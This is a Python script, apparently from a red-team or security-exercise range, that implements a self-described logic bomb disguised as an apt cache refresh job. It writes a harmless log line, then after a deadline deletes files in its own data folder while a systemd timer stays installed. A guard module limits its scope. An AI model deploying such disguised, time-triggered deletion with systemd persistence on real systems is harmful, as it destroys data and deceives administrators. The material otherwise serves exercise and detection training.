#!/usr/bin/env python3
"""apt-cache-refresh: the tier-4 logic bomb.

Looks like a routine cache refresh: appends one timestamped line to its own
log. Past DEADLINE_EPOCH (helper.env next to this script) it deletes the
files inside its one generated data folder - and nothing else - if its
persistence (the timer unit) is still installed. Re-runs after the deadline
delete nothing new. Short runs: no poll loop needed; guard.check() covers the
stop flag and range membership.
"""

import os
import sys
import time
from datetime import datetime, timezone

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)          # apply.sh copies guard.py next to this file
import guard

DATA = os.path.join(HERE, "data")
TIMER = "/etc/systemd/system/apt-cache-refresh.timer"


def read_deadline():
    """DEADLINE_EPOCH from helper.env next to this script (epoch seconds)."""
    try:
        with open(os.path.join(HERE, "helper.env")) as fh:
            for line in fh:
                if line.startswith("DEADLINE_EPOCH="):
                    return int(line.split("=", 1)[1].strip())
    except (OSError, ValueError):
        pass
    return None


def main():
    guard.check(dest=None, path=[os.path.join(HERE, "refresh.log"), DATA],
                root=HERE, stop_flag=guard.STOP_FLAG)
    with open(os.path.join(HERE, "refresh.log"), "a") as fh:
        fh.write("[%s] apt cache refresh check\n" % datetime.now(timezone.utc).isoformat())
    deadline = read_deadline()
    if deadline is None or time.time() < deadline:
        return 0
    if not os.path.exists(TIMER):
        return 0                      # bomb disarmed: persistence removed
    for root, _dirs, files in os.walk(DATA, topdown=False):
        for name in files:
            try:
                os.remove(os.path.join(root, name))
            except OSError:
                pass
    return 0


if __name__ == "__main__":
    sys.exit(main())